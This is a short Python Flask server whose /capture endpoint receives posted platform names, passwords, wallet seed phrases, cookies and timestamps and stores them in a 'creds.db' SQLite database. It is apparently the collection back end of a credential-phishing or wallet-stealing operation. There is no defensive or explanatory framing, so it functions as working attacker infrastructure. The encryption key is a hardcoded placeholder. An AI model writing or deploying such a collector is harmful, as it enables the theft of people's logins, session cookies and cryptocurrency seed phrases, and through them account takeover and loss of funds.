from flask import Flask, request, jsonify
import sqlite3
from Crypto.Cipher import AES
import base64
import os

app = Flask(__name__)

def encrypt_data(data):
    key = b'YOUR_32_BYTE_KEY_HERE_1234567890'
    cipher = AES.new(key, AES.MODE_EAX)
    ciphertext, tag = cipher.encrypt_and_digest(data.encode())
    return base64.b64encode(cipher.nonce + tag + ciphertext).decode()

@app.route('/capture', methods=['POST'])
def capture_credentials():
    data = request.json
    conn = sqlite3.connect('creds.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS credentials 
                 (platform TEXT, password TEXT, seed TEXT, cookies TEXT, timestamp TEXT)''')
    c.execute("INSERT INTO credentials VALUES (?,?,?,?,?)", 
              (data['platform'], encrypt_data(data['password']), 
               encrypt_data(data['seed']), data['cookies'], data['timestamp']))
    conn.commit()
    conn.close()
    return jsonify({'status': 'success'})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5001)